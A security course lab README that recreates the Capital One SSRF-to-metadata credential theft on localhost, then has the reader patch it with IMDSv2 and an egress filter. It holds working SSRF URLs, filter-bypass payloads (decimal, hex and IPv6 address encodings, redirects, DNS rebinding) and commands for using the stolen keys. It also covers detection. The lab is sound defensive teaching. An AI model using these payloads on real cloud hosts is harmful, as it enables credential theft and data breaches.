# Lab 13b — SSRF → IMDS → stolen cloud credentials

**Difficulty:** ★★☆☆☆ · **Time:** 1–2 hours · **Needs:** Python 3 (stdlib only)

## Goal

Reproduce the core of the **Capital One 2019** breach on localhost:

```
 attacker ──GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE──► web app (EC2)
                                                                                    │ server-side GET
                                                                                    ▼
                                                                         IMDS (link-local, no auth in v1)
 attacker ◄────────────── {"AccessKeyId":"ASIA...","SecretAccessKey":...,"Token":...} ◄──┘
 attacker: aws s3 sync s3://... (using the instance role from their own laptop)
```

Then patch it twice, independently:
- **Patched IMDS** (`patched/imds_server.py`): IMDSv2 only. A session token must be obtained by `PUT` with a TTL header, `X-Forwarded-For` is refused, and there's a **hop limit of 1**.
- **Patched app** (`patched/app.py`): an SSRF egress filter that resolves the destination once, blocks internal ranges (including encoding tricks), pins the TCP connection to the validated IP (for `https` it still sends the original hostname as TLS SNI and verifies the certificate against it), refuses redirects, and allows GET only.

The lab's `127.0.0.1:20131` stands in for `169.254.169.254:80`.

## Setup

```bash
cd modules/13-cloud-security/labs/imds-ssrf
python3 vulnerable/imds_server.py 20131 &
python3 vulnerable/app.py 20132 &
curl 'http://127.0.0.1:20132/fetch?url=http://127.0.0.1:20131/latest/meta-data/'
```

## Steps

1. Use the SSRF to walk the metadata tree. Find the role name, then its credentials.
2. Write `exploit/steal_creds.py` (or read the provided one). It must print `EXPLOIT SUCCEEDED` with the `AccessKeyId`.
3. Swap in `patched/imds_server.py` and run the exploit again. Note **two** reasons it fails: GET without a token → 401, and the token `PUT` response is dropped because the app is 2 hops away.
4. Restart the patched IMDS with hop limit 2: `python3 patched/imds_server.py 20131 2`. Does the exploit work now? (It does, because this webhook tester lets you choose the method and headers.) That's why hop limit 1 matters for container hosts, and why IMDSv2 isn't a complete SSRF defense on its own.
5. Run the patched app against the *vulnerable* IMDS and try every bypass: `localhost`, `2130706433`, `0x7f000001`, `127.1`, `[::ffff:127.0.0.1]`. Add a redirect bypass (run your own tiny server on port 20133 that 302s to the IMDS) and confirm that it's blocked. Which check blocks it here, and which would block it if the redirector were on a public IP?
6. `bash test.sh` runs all four combinations.

## Hints

<details><summary>Hint: why can IMDSv2 stop an SSRF?</summary>

Most SSRF bugs let the attacker control only the **URL** of a **GET**. IMDSv2 requires (a) a `PUT`, (b) a custom request header `X-aws-ec2-metadata-token-ttl-seconds`, and then (c) another custom header `X-aws-ec2-metadata-token` on every GET. An SSRF that can't set methods and headers can't do any of that. Open proxies and reverse proxies usually add `X-Forwarded-For`, which IMDSv2 rejects on the PUT. The hop limit caps how far the PUT response can travel (IP TTL).
</details>

<details><summary>Hint: why blocklists on the URL string fail</summary>

`http://169.254.169.254`, `http://2852039166`, `http://0xA9FEA9FE`, `http://[::ffff:a9fe:a9fe]`, `http://169.254.169.254.nip.io`, a DNS name that resolves to it, and a 302 from a server you control all reach the same place. Validate the **resolved IP**, connect to **that IP**, and don't follow redirects.
</details>

## Solution

**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

<details><summary>Exploit chain</summary>

```bash
A=http://127.0.0.1:20132/fetch?url=
curl "${A}http://127.0.0.1:20131/latest/meta-data/iam/security-credentials/"          # -> webapp-prod-role
curl "${A}http://127.0.0.1:20131/latest/meta-data/iam/security-credentials/webapp-prod-role"
# On real AWS the attacker then does, from their own laptop:
export AWS_ACCESS_KEY_ID=ASIA... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity && aws s3 ls
```
</details>

## Why the patch works

- **IMDSv2:** The credential path now requires a session-oriented handshake that a URL-only SSRF can't perform. The hop limit means that even a method- and header-capable SSRF in a container (one extra hop) never receives the token. **It doesn't stop** an RCE on the instance itself, or an SSRF in a process on the host network that can set headers. It also doesn't stop anything with `http_put_response_hop_limit` ≥ 2 when the SSRF can set headers.
- **Egress filter:** It removes the SSRF's ability to reach any internal address, which protects IMDS *and* every other internal service (Redis, Elasticsearch, Kubelet, admin panels). **It doesn't stop** SSRF to external attacker-chosen hosts, or bugs in the filter itself. Prefer an egress proxy with an allowlist where you can. Pinning the IP must not break TLS: `PinnedHTTPSConnection` opens TCP to the checked IP but wraps the socket with `server_hostname=<original host>`, so SNI and certificate hostname checks still use the name (SOLUTION.md §5 demonstrates this).
- **The third layer** (not simulated here) is least privilege on the instance role. Capital One's WAF role could list and read 700+ buckets. In production also add the **GuardDuty** finding `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS`, and the `aws:EC2InstanceSourceVPC` / `aws:EC2InstanceSourcePrivateIPv4` condition keys, which are only present on instance-credential calls. Use them in an SCP/RCP to deny instance credentials when they're used from outside your VPC.

## Detection idea

- VPC flow logs / host eBPF: any process other than the SDK/agent connecting to `169.254.169.254`.
- CloudTrail: calls made with an `ASIA...` key whose `userIdentity.arn` is an EC2 role session and whose `sourceIPAddress` isn't the instance's NAT/EIP. GuardDuty does this for you (`InstanceCredentialExfiltration.OutsideAWS` / `.InsideAWS`).
- App logs: `/fetch` requests whose `url` parameter resolves to link-local or private space, even when they're blocked. Those are reconnaissance.
- The CloudWatch metric `MetadataNoToken` shows IMDSv1 calls still happening before you enforce v2.

## Running it against a real AWS sandbox

In your **own** sandbox account:
- **CloudGoat** `ec2_ssrf` and `cloud_breach_s3` scenarios. The latter is modelled on Capital One: `./cloudgoat.py create cloud_breach_s3`, then curl the reverse proxy with `Host: 169.254.169.254`. Always run `./cloudgoat.py destroy all` afterwards.
- **Stratus Red Team:** `stratus detonate aws.credential-access.ec2-steal-instance-credentials` steals instance credentials and uses them from outside the instance. Check that GuardDuty raises `InstanceCredentialExfiltration` (it can take 15+ minutes).
- **Enforce IMDSv2:** `aws ec2 modify-instance-metadata-options --instance-id i-... --http-tokens required --http-put-response-hop-limit 1`. Make it the account default with `aws ec2 modify-instance-metadata-defaults --http-tokens required`, and back it with an SCP that denies `ec2:RunInstances` unless `ec2:MetadataHttpTokens = required`.

## Stretch goals

1. Add an open-redirect server to the exploit and prove the patched app's "no redirects" rule matters (temporarily set it to follow redirects).
2. Implement DNS rebinding against a naive filter that resolves once to check and again to connect.
3. Add an SCP-style check to the IAM evaluator from lab 13a: deny any call whose `aws:EC2InstanceSourceVPC` is missing for EC2 role sessions.
